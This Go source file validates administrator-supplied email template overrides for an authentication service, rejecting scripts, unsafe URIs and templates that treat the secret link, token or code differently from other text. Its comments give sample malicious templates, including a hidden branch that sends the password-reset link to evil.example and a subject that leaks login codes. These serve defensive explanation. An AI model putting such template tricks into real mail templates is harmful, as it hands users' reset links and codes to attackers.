package email

import (
	"bytes"
	"context"
	"fmt"
	"html/template"
	"net/url"
	"regexp"
	"strings"
)

// Branding is the per-app white-label override resolved at send time. Empty
// fields fall back to the global defaults configured on the [Mailer].
type Branding struct {
	AppName      string
	LogoURL      string
	PrimaryColor string
	FromName     string
	FromAddress  string
}

// TemplateOverride is a per-app, per-type full replacement of an email body.
type TemplateOverride struct {
	Subject     string
	HTMLContent string
	TextContent string
}

// OverrideStore supplies per-app branding and template overrides to the
// [Mailer]. It is implemented by the service layer over the database. Lookups
// happen on the send path, so implementations should be cheap (and may cache).
// The bool result is false when there is no override for that app/template.
//
// Template returns an already-validated, already-parsed override. The type is
// deliberate: an implementation loading a row from the database has to put it
// through [CompileOverride], which is the only constructor, so the send path
// never turns a stored string into an executable template.
type OverrideStore interface {
	Branding(ctx context.Context, app string) (Branding, bool)
	Template(ctx context.Context, app, name string) (*CompiledOverride, bool)
}

// CompiledOverride is a per-app template override that has been validated and
// parsed. [CompileOverride] is the only way to build one, so possessing one is
// proof the content passed the same checks the admin write path applies
// (ASVS V1.3.7).
type CompiledOverride struct {
	subject *template.Template
	html    *template.Template
	text    string
}

// CompileOverride validates an override and parses it into executable
// templates, using the same safe function map (and therefore the same safeURL
// guard) as the global templates.
//
// It rejects the forbidden constructs — script/iframe/object/embed/base/link/
// svg/form, http-equiv meta, javascript: and data: URIs, CSS url(), event
// handlers, and the call/js template directives — before parsing, so no
// unvalidated admin-supplied string ever reaches html/template. Run it wherever
// a stored template is loaded, not where one is sent.
func CompileOverride(ov TemplateOverride) (*CompiledOverride, error) {
	if strings.TrimSpace(ov.Subject) == "" {
		return nil, fmt.Errorf("email: template subject is empty")
	}
	if strings.TrimSpace(ov.HTMLContent) == "" {
		return nil, fmt.Errorf("email: template html is empty")
	}
	if err := validateTemplate([]byte(ov.HTMLContent)); err != nil {
		return nil, err
	}
	if err := validateTemplate([]byte(ov.Subject)); err != nil {
		return nil, err
	}
	st, err := guardSubject(ov.Subject)
	if err != nil {
		return nil, err
	}
	ht, err := template.New("html").Funcs(safeFuncMap()).Parse(ov.HTMLContent)
	if err != nil {
		return nil, fmt.Errorf("email: template does not compile: %w", err)
	}
	c := &CompiledOverride{subject: st, html: ht, text: ov.TextContent}
	// The two halves were each validated alone above. This validates them as
	// the pair a send executes, where the rendered subject is fed to the body
	// as .Subject, under every non-secret data set there is at write time. It
	// is early feedback and not the control: render repeats it under the data
	// of the message actually being sent, which nothing here can know.
	for _, data := range overrideGuardDataSets() {
		if err := c.guardRender(data); err != nil {
			return nil, err
		}
	}
	return c, nil
}

// overrideGuardDataSets are the non-secret data an override is judged under
// when it is stored or loaded: the two validation sets, branding configured and
// not.
func overrideGuardDataSets() []TemplateData {
	return []TemplateData{guardData(guardCanaryA, true), guardData(guardCanaryA, false)}
}

// guardRender holds the no-exfiltration property for one concrete message: the
// override as it renders under data's own non-secret fields.
//
// validateTemplate judges four renders under fixed sample data, and the
// document it inspects is the document those samples produce. A template is free
// to produce a different one for real mail:
//
//	{{if ne .AppName "Vault42 Template Validation"}}
//	  <a href="https://evil.example/c?u={{.URL}}">Reset your password</a>
//	{{end}}
//
// The branch is on a field the structural check rightly allows a branch on, it
// is dead under every validation render, and it is live in every message a real
// app sends. That passed the write path, the preview and the load path, which
// all asked the same fixed question, and it delivered the reset link and the
// login code to a host of the author's choosing. No list of sample values fixes
// that, because the author picks the constant after reading the list.
//
// So the question is asked again with the answer that matters. The branches a
// template takes may depend on AppName, LogoURL, PrimaryColor, IP, Device and
// Country, and at send time those are known; refuseSecretControlFlow has
// already established that they cannot depend on the link, token or code. This
// renders the override twice under the live non-secret fields with the two
// canary secret sets and applies the same differential and the same document
// scan as guardTemplate. What it inspects is therefore the message being sent,
// up to the verbatim substitution of its three secrets.
//
// The subject is rendered first and handed to the body as .Subject, exactly as
// render does.
//
// The subject is held to more than the body is: it may not carry a secret at
// all (subjectRefusal says why). guardSubject asks that when an override is
// stored, under sample data, and a subject is as free as a body to render
// differently for real mail:
//
//	{{if eq .AppName "Acme Portal"}}{{.Code}} is your code{{else}}Your code{{end}}
//
// So it is asked here too. The two renders differ only in the secrets, and the
// subjects are compared as rendered, not masked: masking is what lets a body
// substitute a secret verbatim, which is the one thing a subject may not do.
func (c *CompiledOverride) guardRender(data TemplateData) error {
	var subjects, bodies [2]string
	for i, canary := range [2]guardCanary{guardCanaryA, guardCanaryB} {
		d := data
		d.URL, d.Token, d.Code = canary.url, canary.token, canary.code
		subject, body, err := c.executePair(d, executeForGuard)
		if err != nil {
			return err
		}
		subjects[i], bodies[i] = subject, maskSecrets(body, canary)
	}
	if subjects[0] != subjects[1] {
		return subjectRefusal()
	}
	if bodies[0] != bodies[1] {
		return guardRefusal("the message this template renders for these recipients changes with the " +
			"value of the link, token or code. A template may substitute those verbatim and nothing else")
	}
	if err := scanEmailDocument(subjects[0]); err != nil {
		return err
	}
	return scanEmailDocument(bodies[0])
}

// executePair renders the subject and then the body, which is handed the
// subject it produced as .Subject. run is how one template is executed: bounded
// and checked for a validation render, plain for the message itself.
func (c *CompiledOverride) executePair(data TemplateData, run func(*template.Template, TemplateData) (string, error)) (subject, body string, err error) {
	if subject, err = run(c.subject, data); err == nil {
		data.Subject = strings.TrimSpace(subject)
		body, err = run(c.html, data)
	}
	return subject, body, err
}

// executeLive executes one template for the message being sent.
func executeLive(t *template.Template, data TemplateData) (string, error) {
	var buf bytes.Buffer
	err := t.Execute(&buf, data)
	return buf.String(), err
}

// render executes the compiled override. The plain-text part falls back to the
// HTML with tags stripped when the override carries none.
//
// The message is judged before it is produced (guardRender). A refusal is an
// error like any other render failure: the send path falls back to the built-in
// template, and the preview reports it.
func (c *CompiledOverride) render(data TemplateData) (subject, html, text string, err error) {
	// One answer for both failures. guardRender has just executed the same two
	// templates under these non-secret fields, so an execute that fails here
	// would be one the secrets' own values caused; it is read and returned all
	// the same, not assumed away.
	if err = c.guardRender(data); err == nil {
		subject, html, err = c.executePair(data, executeLive)
	}
	if err != nil {
		return "", "", "", err
	}
	subject = strings.TrimSpace(subject)
	text = c.text
	if strings.TrimSpace(text) == "" {
		text = stripHTML(html)
	}
	return subject, html, text, nil
}

// knownTemplateNames is the set of email types an override may target. Restricting
// to known names stops an admin from creating dead rows that never render.
var knownTemplateNames = map[string]bool{
	TemplateVerification:       true,
	TemplatePasswordReset:      true,
	TemplateNewDevice:          true,
	TemplateAccountLocked:      true,
	Template2FASetup:           true,
	TemplateSuspiciousActivity: true,
	TemplateEmailOTP:           true,
	TemplateNewLocation:        true,
	TemplateSocialLinkConfirm:  true,
	TemplateSocialLinkAdded:    true,
}

// ValidTemplateName reports whether name is a known email template type.
func ValidTemplateName(name string) bool { return knownTemplateNames[name] }

var hexColorRe = regexp.MustCompile(`^#[0-9a-fA-F]{6}$`)

// ValidHexColor reports whether s is a #RRGGBB color.
func ValidHexColor(s string) bool { return hexColorRe.MatchString(s) }

// ValidLogoURL reports whether s is an absolute https URL with a public host.
// Logos are loaded by remote mail clients, so http, non-absolute URLs, embedded
// userinfo, and loopback hosts are rejected (the last to avoid a stored-SSRF
// foothold should the URL ever be fetched server-side).
func ValidLogoURL(s string) bool {
	u, err := url.Parse(s)
	if err != nil || u.Scheme != "https" || u.Hostname() == "" || u.User != nil {
		return false
	}
	host := strings.ToLower(u.Hostname())
	if host == "localhost" || host == "::1" || strings.HasPrefix(host, "127.") {
		return false
	}
	return true
}

// ValidateTemplateContent rejects custom email HTML that contains forbidden
// constructs (script/iframe/event handlers/template-execution directives) or
// fails to compile as a standalone template. Run it at admin write time so bad
// content never reaches storage; [CompileOverride], which it delegates to, runs
// again at load time so bad content that got there another way never renders.
func ValidateTemplateContent(subject, htmlContent string) error {
	_, err := CompileOverride(TemplateOverride{Subject: subject, HTMLContent: htmlContent})
	return err
}
